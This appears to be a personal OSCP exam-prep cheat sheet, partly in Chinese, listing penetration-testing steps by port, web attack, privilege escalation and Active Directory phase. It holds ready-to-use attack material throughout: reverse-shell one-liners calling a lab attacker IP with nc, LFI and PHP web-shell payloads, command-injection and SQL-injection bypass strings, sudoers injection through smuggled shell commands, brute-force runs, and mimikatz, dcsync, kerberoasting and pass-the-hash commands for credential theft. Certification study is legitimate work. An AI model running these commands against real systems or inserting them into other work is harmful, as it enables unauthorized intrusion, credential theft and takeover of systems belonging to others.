Welcome to the OSCP wiki!
----------------------------
# autoscan at first
`sudo env "PATH=$PATH" autorecon 192.168.195.248`
(Another method: try “ `rustscan -a <IP> -- -sV -A `”)

see nmap port report:
find 
```
- os info
- host info 
- domain info:  
e.g
in http-title

- find service version info
```

# initial recon
## common ports
### 161/udp (SNMP)
```
snmpwalk -v 2c -c public 192.168.190.149 NET-SNMP-EXTEND-MIB::nsExtendOutputFull
snmpbulkwalk -c public -v2c 192.168.182.149 . --》 里面包含的信息比autorecon的多。。比如password
sudo nmap -sU -A -p161 192.168.248.145

or try "snmp-check" tool
snmp-check 192.168.169.42

```

### 21/tcp (FTP)
```
///anonymouse login
ftp anonymous@192.168.x.x

///FTP bruteforce for username and password 
`hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt ftp://192.168.243.183`

///Download all files from FTP folder
wget -r ftp://anonymous:@192.168.218.157/backup

///Try to upload a file
put <local file>

///
The default dic for anonymouse connection is “/var/ftp” → may be useful in LFI attack
```


### 22/tcp (SSH)
```
ssh -i id_rsa/id_ecdsa -p 2222 dave@192.168.50.201 -t "bash --noprofile"
```
遇到bash command restriction问题：https://github.com/WDavid404/OSCP/issues/5#issuecomment-2493492534


SSH brute force (weak password policy)
```
Note：先试试用username作为password登陆ssh能否成功

hydra -L user -P /usr/share/wordlists/rockyou.txt ssh://$IP -V 
hydra -L user -P user ssh://$IP -V -u                  (check if user and password are same)
hydra -L user -P user ssh://$IP -V 
hydra -l gaara -P /usr/share/wordlists/rockyou.txt ssh://192.168.163.142:22

or when you don't have user info
nmap -p 22 --script ssh-brute.nse <target> -vvv
```

### 25/tcp (SMTP)
https://github.com/WDavid404/PG-Box/issues/14
```
OpenSMTPD v2.0.0 --> REC exploit
```

### 53/tcp (DNS)
```
dig  @<Target IP> -x <Target IP>
--> get domain name

dig axfr @<Target_IP> <domain name>
--> get more subdomain info
```
Case: https://github.com/WDavid404/PG-Box/issues/48#issuecomment-2295267856


### 88/tcp (Kerberos)
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2009579377
```
~/Downloads/OSCP-Tools/kerbrute/kerbrute_linux_arm64  userenum --domain "hutch.offsec" --dc 192.168.169.165   /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t 100 


/usr/share/doc/python3-impacket/examples/GetNPUsers.py <DC1>.<DC2>/ -dc-ip $IP -request

```


### 113/tcp (Ident)
`ident-user-enum 192.168.202.60 22 53 113 5432 8080 10000 (---> use ports those are openning on the target host)`

![image](https://github.com/user-attachments/assets/0db75d06-cde8-40e3-8b73-2d583b049f44)
https://github.com/WDavid404/PG-Box/issues/63


### 135/tcp(rpcclient), 3389/tcp (xfeerdp), 5985/tcp(evil-winrm), 5901/tcp(vncview)
https://github.com/WDavid404/OSCP/issues/5#issuecomment-1775021405
```
Try anonymous access RPC service and enum user
rpcclient -U '' -N 192.168.241.175

then, 
input "enumdomusers" command
```


### 139/tcp, 445/tcp (SMB)
```
///vuln scan
nmap -script smb-vuln* -p 139,445 -oN smb-vuln-scan <target IP>

///recon
enum4linux -a target_ip
smbclient -L //<IP> (to list share folder)
smbmap -u null -p "" -H 192.168.198.55 -P 445 -r 2>&1 
crackmapexec smb 192.168.50.242 --shares

crackmapexec smb 192.168.50.242 -u john -p "password#12" --shares
smbclient //active.htb/Replication  (access a share dir as anonymous user)

///To list all files on a shared dir(e.g. Password Audit)
smbclient //192.168.241.175/'Password Audit' --user='V.Ventz%HotelCalifornia194!' -c 'recurse;ls'
```

Trying upload a file to SMB or FTP
If we succcessfuly login to SMB or FTP
- try upload a reverse file 
-  we can also upload files with the same file name as we've known and see if we can get reverse shell from the target
- -- e.g 
                      product-control:      ` rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.45.220 1234 > /tmp/f`
                      web-control:         `nc -e /bin/sh 192.168.45.220 1235`

google for exploit
- e.g. How to exploit port 6667


### 143/tcp, 993/tcp (imap)
```
///Banner grabbing
nc 192.168.120.132 143

/// If the server supports NTLM auth (Windows) you can obtain sensitive info (versions):
root@kali: telnet example.com 143
* OK The Microsoft Exchange IMAP4 service is ready.
>> a1 AUTHENTICATE NTLM
+
>> TlRMTVNTUAABAAAAB4IIAAAAAAAAAAAAAAAAAAAAAAA=
+ TlRMTVNTUAACAAAACgAKADgAAAAFgooCBqqVKFrKPCMAAAAAAAAAAEgASABCAAAABgOAJQAAAA9JAEkAUwAwADEAAgAKAEkASQBTADAAMQABAAoASQBJAFMAMAAxAAQACgBJAEkAUwAwADEAAwAKAEkASQBTADAAMQAHAAgAHwMI0VPy1QEAAAAA

///nmap scan
Use nmap plugin imap-ntlm-info.nse

```
https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-imap.html


### 873/tcp (Rsync)
https://github.com/WDavid404/PG-Box/issues/48#issuecomment-2290436865


### 2049/tcp (NFS)
https://github.com/WDavid404/PG-Box/issues/48#issuecomment-2288781637
```
showmount -e 192.168.183.184
--->
Export list for 192.168.183.184:
/srv/nfs4/backups *
/srv/nfs4         *

then, mount on /backups and view the files present
$ sudo mount -t nfs 192.168.183.184:/srv/nfs4/backups ~/pg/linux/charlotte/mnt/ -o nolock
$ cd mnt
$ ls -la  
.. 
```

### 3306/tcp (mysql)
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2036961705
```
//try access without password
mysql -u root -h 192.168.171.74 -p --skip-ssl (try common credential root:root)
mysql -u root -h 192.168.193.11 --port 3306 --skip-ssl

//Bruteforce password attack for root user
hydra -l root -P /urs/share/wordlists/rockyou.txt mysql://192.168.226.118

//update admin‘s password on mysql 
[kali] To generate md5 hash for password '12345'
echo -n '12345' |md5sum; echo " "
--> 827ccb0eea8a706c4c34a16891f84e7b
then,
[target] UPDATE wp_users SET user_pass="827ccb0eea8a706c4c34a16891f84e7b" where id=1;
```

### 5432/tcp postgresql
```
psql -h 192.168.50.63 -p 5432 -U postgres (try login with postgres:postgres)
postgres=# \l --》 list databases
postgres=# \c <DB name>  --> connect to the database
e.g. postgres=# \c confluence
\dt --> show tables
confluence=# select * from cwd_user;
select version();  ## get version info
```
Nibbles box: https://github.com/WDavid404/PG-Box/issues/67

=============================
## HTTP port
### check robots.txt
Note: sometimes, we need to bypass user-agent restirction (e.g. only search engine can access robots.txt):
```
curl  --user-agent “Google/1.0” <IP>:<port>/robots.txt
或者 User-Agent: googlebot
```

### check the source code of web page
```
- check such as Title, Tab page title (别忘了把滚动条划到最底端)
- credentials info (--> search "password"?)
- sub-domain URL (--> search with a known domain info)
```

#### check CMS
```
- check CMS version from Burp suite (response header or body),   help page, etc
- Sometime, we can read version info from URL path. e.g. "http://IP/exhibitor/【v1】/ui/index.html"
```

### Using feroxbuster/gobuster/ffuf/dirb
https://github.com/WDavid404/OSCP/issues/5#issuecomment-1870327729
#### 1. try to find sub-dir/file page:
```
--wordlist---
/usr/share/wordlists/dirb/common.txt (1st choice)
/usr/share/seclists/Discovery/Web-Content/big.txt (2nd try)
/usr/share/wordlists/seclists/Discovery/Web-Content/quickhits.txt （3rd-1 也需要的）
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt (3rd-2 try)

---common usage---
gobuster dir -u http://192.168.50.242 -w /usr/share/seclists/Discovery/Web-Content/big.txt
gobuster dir -u http://192.168.50.242 -w /usr/share/seclists/Discovery/Web-Content/big.txt  -t 5 -b 400,403,404 -x ".php,.zip,.txt,.git,.md,.pdf"  (注意：-x的参数必须要有双引号. 而且双引号里面的内容之间不能有空格)
```
#### 1-2. try to find subdomin/vhost enumeration
```
ffuf -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://oscp.exam/ -H "Host: FUZZ.oscp.exam" -fw 5338 
--> after finding,  eidt /etc/hosts file and added this subdomain on the same line
```

#### 1-3. try to search for zip, backup files: 
` feroxbuster -u https://oscp.example.com:8443 -k -C 404  -x zip -B`

### Try adding "X-Forwarded-for:localhost" and use proxy (burp suite) to bypass some restriction web page
`"X-Forwarded-for:localhost"`

### Trying LFI, Xpath, XXE attacks
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2243034120
```
#### Common LFI: 
../../../../../../../../etc/passwd
php://filter/convert.base64-encode/resource=../../../../../../../../etc/passwd
php://filter/resource=../../../../../../../../etc/passwd
data://text/plain,<?php%20echo%20system('ls');?>
data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"  
(Note: The base64 code above is "echo -n '<?php echo system($_GET["cmd"]);?>'")
'+and+die(show_source('/etc/passwd'))+or+'
'+and+die(system("whoami"))+or+'
```

### Command Injection
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2194880244
common cases:
```
<IP> | <Command>  (127.0.0.1 | id)
<IP> ; <Command>. (127.0.0.1 ; id)
<IP> && id 
<IP> || id 
```



### 场景：当遇到login画面时
#### 思路1，尝试default credential
(1) google “<service name> default credentials”
(2) https://github.com/WDavid404/OSCP/issues/5#issuecomment-2599371086

#### 思路2. 尝试bypass方法 or SQL injection
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2600825055
```
<username>' OR 1=1 #
'OR '' = '
<username>'--
' union select 1, '<user-fieldname>', '<pass-fieldname>' 1--
'OR 1=1--

需要用到BurpSuite（条件：代码里用到了strcmp命令，比如`if(strcmp($PASSWORD, $_GET['password']) == 0)`这类的语句）
password[]=‘’

```

#### 思路3. 生成wordlist进行bruteforce
提示：生成的wordlist也可以同时作为username list和password list使用。
https://github.com/WDavid404/OSCP/issues/5#issuecomment-1914520712
```
case1:
cewl http://192.168.190.79/joomla/administrator/ -d 4 -m 5 -w cewl2.txt

case2:
cewl http://192.168.171.61:8081/ | grep -v CeWL > passwords.txt
cewl --lowercase http://192.168.171.61:8081/ | grep -v CeWL  >> passwords.txt

Note: 
-d 4-> means depth to spider to  , more depth returns better results,default is 2
-m -> maximum word count 
-w -> write output to
--url -> target url
```

### 场景：遇到comment或blog提交项目
```
<script>alert(1)</script>
<img src="" onerror="alert(document.cookie)">
<?php phpinfo(); ?>
{{7*7}}
7*7
```

### 场景：当web服务或API支持upload文件的时候
#### 思路1. 上传reverse shell文件，但是需要找到可以执行这个文件的path
#### 思路2. 上传authorized_keys到某user的.ssh目录下

### wordpress scan
https://github.com/WDavid404/OSCP/issues/5#issuecomment-1872680572
```
wpscan --url http://192.168.50.244 -e u,p --plugins-detection aggressive
```

### get extra info from pdf, photos
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2096001093
```
-  exiftool -a -u PDF_NAME.pdf
- exiftool xxxx.jpg
- steghide extract -sf filename.jpg
```

## Password crash for files
https://github.com/WDavid404/Note_tryhackme/issues/6#issuecomment-2272862342
- pdf2john
- zip2john
- ssh2john
- keychians2john
etc


## Active Directory 
### ！Add DC domain into /etc/hosts！
### common tools
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2009579377
- [On kali] ldapsearch for 389/tcp enumeration
- [On kali] Responder tool to get NTML hash info
- [On kali] upload file/ntlm_theft and responder 
-  [On kali] kerbrute:  Kerberos pre-auth bruteforcing 
- [On kali] netexec (instead of crackmapaexec), impacket-GetNPUsers/GetNPUsers.py,  impacket-GetUserSPNs，targetedKerberoast.py, secrets-dump  to get more users' hash info. 
- [On kali] impacket-psexec: login to the host as admin
- [On kali] impacket-mssqlclient 

### bloodhound
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2266691234
one example: 
 https://daemonexala.medium.com/hack-the-box-forest-without-metasploit-tjnulls-list-for-oscp-3260e035a4bd
 
 
 
============================= 
# PE phase

## PE for linux standalone
auto enum tool
```
linpeas -a

Afterwards,
--> search keyword: "intersting" and "Interesting"
--> search keyword: backup (e.g. "/var/backups/sendmail.php.bak")
```
 
manual enum check
```
先试着用username作为password，‘su <username>’一下试试

id (check if user belong to “docker” or “lxd” group or something)
sudo -l (check what commands current user can run with sudo privilege)
cat /etc/passwd | grep bash ()
cat /etc/crontab (cronjobs running)
ls -al /etc/cron*
cat .bash_history (passwords saved in history)
env (passwords saved in environment variable)
uname -ar (kernel exploits)
cat /etc/*-release (kernel exploits)
ss -tulnp (check for any potential services running)   ---------> curl 127.0.0.1:<port>  
getcap -r / 2>/dev/null (capabilities)
find / -perm -u=s -type f 2>/dev/null (SUID)
find / -perm -g=s -type f 2>/dev/null (SGID)
sudo --version (public exploits)
ls -la /etc/passwd (writable /etc/passwd)
ls -la /etc/shadow (writeable /etc/shadow)
ps aux | grep -i "root" --color=auto

find / -name cronlog 2>/dev/null          ----- check cron job log info
find / -writable 2>/dev/null                
find / -perm -o+w -type f 2>/dev/null | grep /proc -v        --- checck writable files under  /proc dir

### check if there is any config file on the following dirs.
/var/www/
such as /var/www/html/wp-config.php file
"cat wp-config.php | grep DB"

### search interesting files
find / -name *backup*.zip -type f 2>/dev/null

ls -al /var/backups/
--> maybe found some files. e.g. "/var/backups/sendmail.php.bak"

cd /home
#grep -rnH "password" .
grep -rinE '(password|username|user|pass|key|token|secret|admin|login|credentials)' .

cd /var/www/
grep -rnH "password" .
#grep -rinE '(password|username|user|pass|key|api|token|secret|admin|login|credentials)' .

#find .dat file contains SHA string: 
find /opt/ofbiz/runtime/data/derby/ofbiz/seg0 -type f -name “*.dat” -exec grep “SHA” {} \;
 
#check if credentials stored in .bash_history
find /home -name .bash_history -exec cat {} \;

### check config files
/etc/phpmyadmin/config-db.php

### check mail files
ls -al /var/spool/mail/

### pspy64
try `timeout 180 ./pspy64 -i 1000` (--> will monitor 180seconds)

### try su to switch user to root  
`su root`,   
`su` 

### Some special cases
Abuse some tools to implement `'<username> ALL=(ALL) NOPASSWD: ALL'>> /etc/sudoers ` or `chmod u+s /bin/bash`

- Case1:   
/usr/local/bin/log_reader "1.log&&echo 'observer ALL=(root) NOPASSWD: ALL' >> /etc/sudoers"
sudo bash

- Case2:   
echo "matryoshka ALL=(ALL) NOPASSWD: ALL" >  images/sudoers.jpg
sudo ./image_tool -b images/sudoers.jpg /etc/sudoers
su

- Case3:
/usr/local/bin/log_reader "1.log;chmod +s /bin/bash"
/bin/bash -p


- case4
if 'sudo -l --> /bin/nice /notest/*'
so, we can do as below: 
webadmin@serv:~$ echo "/bin/bash" >> root.sh
webadmin@serv:~$ chmod +x root.sh
webadmin@serv:~$ sudo /bin/nice [[/notes/../home/webadmin/root.sh]]  

```
  
## PE for windows standalone
```
winpeas tool
 ---> Search keywork "intersting" and "Interesting",  find backup (.zip) file, credential info in registry, etc

whoami /priv
---> impersonate tool:  https://github.com/WDavid404/OSCP/issues/5#issuecomment-2036484319

runas tools
--> https://github.com/WDavid404/OSCP/issues/5#issuecomment-2271228147

systeminfo
net user
net localgroup administrator

///关键文件查找
PS C:\Users\dave > Get-ChildItem -Path C:\Users -Include *log*,*backup*,*ini,*.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
///kdbx文件搜索
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue

///SAM,SYSTEM文件搜索
Get-ChildItem -Path C:\Windows\system32 -Include SAM -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\Windows\system32 -Include SYSTEM -File -Recurse -ErrorAction SilentlyContinue

//find txt files under c:/users
c:/users > dir /s/b *.txt

//check history
cat C:\Users\Administrator(, and also check other users)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

//// List up services runing 运行的服务一览
PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

///提取某个service的info
PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Where-Object {$_.Name -like 'freeSWITCH'}

///Check if Unquoted Service Path service exist
wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """    

## schedule task  task一览
PS > tasklist 
PS C:\Users\steve> schtasks /query /fo LIST /v | select-string "Task To Run:"
PS c:\users\steve> get-scheduledtask

## env variables
echo $env:path ----> shows all path info without skip..
Get-ChildItem -Path Env:
Get-ChildItem -Path Env:PATH

PS C:\Users\dave> Get-LocalGroupMember administrators

PS C:\Users\dave> Get-History
PS C:\Users\dave> (Get-PSReadlineOption).HistorySavePath

## using icacls <folder or file>
PS C:\Users\dave> icacls "C:\xampp\apache\bin\httpd.exe"
PS C:\Users\dave> icacls "C:\Program Files"
PS C:\Users\dave> Restart-Service BetaService

netstat -ano   --> find local port

## 查看一些配置文件，
比如 wp-config.php


## show credential info
cmdkey /list

## Check registry keys
// FOR DEFAULT USER
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultUserName -ErrorAction SilentlyContinue).DefaultUserName

// FOR DEFAULT PASSWORD
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultPassword -ErrorAction SilentlyContinue).DefaultPassword

// SSH Host Keys
reg query "HKCU\Software\SimonTatham\PuTTY\SshHostKeys\"

//SSH Key in registry
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'

// Check the values saved in each session, user/password could be there
e.g. for PuTTY tool 
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" 


## Try to find interesting service

## SAM and SYSTEM files
we can also search SAM, SYSTEM file under windows/system32 folder
then, crack them on kali -→ 
` impacket-secretsdump -sam SAM -system SYSTEM LOCAL`
 
## To show hide files and folders.
cmd.exe /c dir /a C:\

## Abuse privileges attribute in Windows
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2339379846
- [PE]SeRestorePrivilege
- [PE]SeManageVolumePrivilege --> use [SeManageVolumeExploit.exe](https://github.com/CsEnox/SeManageVolumeExploit/releases/download/public/SeManageVolumeExploit.exe)
- [PE]AlwaysInstallElevated (https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)


## try to find any saved credentials which is already installed on this machine like ssh putty etc
https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#files-and-registry-credentials


```


## Active Directory env

```
### ！Add DC info to /etc/hosts！
Add DC domain into /etc/hosts

### enable RDP mode
netexec smb <IP> -u <username> -p <password>  -M rdp -o ACTION=enable   

### get current domain info
PS C:\Users\stephanie> [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
or 
PS C:\Users\stephanie> ([adsi]'').distinguishedName


### user
net user /domain
net user <username>

net user <username> <password> /add /domain

net group "<groupname>" /add <username>

### change user's password
net user <username> <new password>  --> for local user
net user <username> <new password> /domain --> for domain user

### delete a user from group
net group <groupname> <username> /del /domain

```


To get more hash info ---> mimikatz tool and Rubeus.exe
```
powershell -ep bypass
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
.\mimikatz.exe "token::elevate" "lsadump::sam" "exit"

/// dcsync
mimikatz # lsadump::dcsync /user:corp\Administrator
mimikatz # lsadump::dcsync /user:corp\<username>
.\mimikatz.exe "privilege::debug" "lsadump::dcsync /domain:oscp.exam /user:Administrator" "exit"

/// Kerberoasting
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
[option] hashcat -m 13100 <hashfile> <Wordlists> -r <rule> --force

```

To get password info:  
1.check ALL user's history info
`cat C:\Users\Administrator (and other users)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
` 

2. show credential info
`cmdkey /list`

3. find credential info in registry, etc
```
# FOR DEFAULT USER
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultUserName -ErrorAction SilentlyContinue).DefaultUserName

# FOR DEFAULT PASSWORD
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultPassword -ErrorAction SilentlyContinue).DefaultPassword
```

4. we can also search SAM, SYSTEM file under windows/system32 folder
then, crack them --> 
`impacket-secretsdump -sam SAM -system SYSTEM LOCAL`

THEN, Lateral movement 
check whether credetial info are avaible for lateral movement:           
`netexec winrm 10.10.167.140-142 -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' (--local-auth)
` 
login via winrm          
`evil-winrm  -H 4979d69d4ca66955c075c41cf45f24dc -u tom_admin  -i 10.10.167.140
` 
 login to MSSQL server:
`impacket-mssqlclient oscp.exam/sql_svc:Dolphin1@10.10.209.148 --windows-auth `

5. Run as administrator
Using PsExec, PsExec.exe, Runas, Invoke-RunasCs.ps1
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2271228147

### Group Managed Service Account (gMSA)
https://github.com/WDavid404/OSCP/issues/35#issuecomment-2658080677
  
### How to create a Silver Ticket
https://github.com/WDavid404/PG-Box/issues/59#issuecomment-2283040937
https://github.com/WDavid404/OSCP/issues/23#issuecomment-1958975629

### How to create a golden Ticket (for persistence, after we got AD cred)
https://github.com/WDavid404/OSCP/issues/24#issuecomment-1960660170
